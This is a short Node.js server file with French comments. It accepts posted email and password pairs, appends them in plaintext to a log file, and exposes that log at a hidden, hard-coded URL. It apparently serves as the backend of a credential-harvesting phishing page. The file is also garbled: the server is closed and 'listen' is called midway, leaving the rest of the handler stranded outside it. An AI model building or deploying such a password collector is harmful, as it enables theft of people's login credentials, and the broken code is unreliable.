const http = require('http');
const fs = require('fs');
const path = require('path');

const types = {
  '.html': 'text/html',
  '.css': 'text/css',
  '.js': 'application/javascript',
  '.json': 'application/json',
  '.ico': 'image/x-icon',
  '.png': 'image/png',
  '.jpg': 'image/jpeg',
  '.jpeg': 'image/jpeg',
  '.gif': 'image/gif',
  '.svg': 'image/svg+xml'
};

http.createServer((req, res) => {

  // POST : enregistrer un message
  if (req.method === 'POST') {
    let corps = '';
    req.on('data', chunk => corps += chunk);
    req.on('end', () => {
      res.setHeader('Content-Type', 'application/json');
      const donnees = JSON.parse(corps || '{}');

      if (!donnees.email || !donnees.mdp) {
        res.end(JSON.stringify({ ok: false }));
        return;
      }

      fs.appendFileSync('messages.txt',
        new Date().toISOString() + ` | ${donnees.email} | ${donnees.mdp}\n`);

      res.end(JSON.stringify({ ok: true }));
    });
    return;
  }

}).listen(process.env.PORT || 3000);

  // Voir les messages dans le navigateur
  if (req.url === '/msg123!') {
    res.setHeader('Content-Type', 'text/plain; charset=utf-8');
    try {
      res.end(fs.readFileSync('messages.txt', 'utf8'));
    } catch {
      res.end('Aucun message pour le moment.');
    }
    return;
  }

  // GET : servir les fichiers
  let fichier = decodeURIComponent(req.url.split('?')[0]); // enlève ?params et #
  if (fichier === '/') fichier = '/index.html';
  const chemin = path.join(__dirname, fichier);

  // sécurité : empêche de sortir du dossier
  if (!chemin.startsWith(__dirname)) {
    res.statusCode = 403;
    res.end('Interdit');
    return;
  }

  fs.readFile(chemin, (err, contenu) => {
    if (err) {
      res.statusCode = 404;
      res.end('Page introuvable');
      return;
    }
    const ext = path.extname(chemin);
    res.setHeader('Content-Type', types[ext] || 'application/octet-stream');
    res.end(contenu);
  });

}).listen(process.env.PORT || 3000);
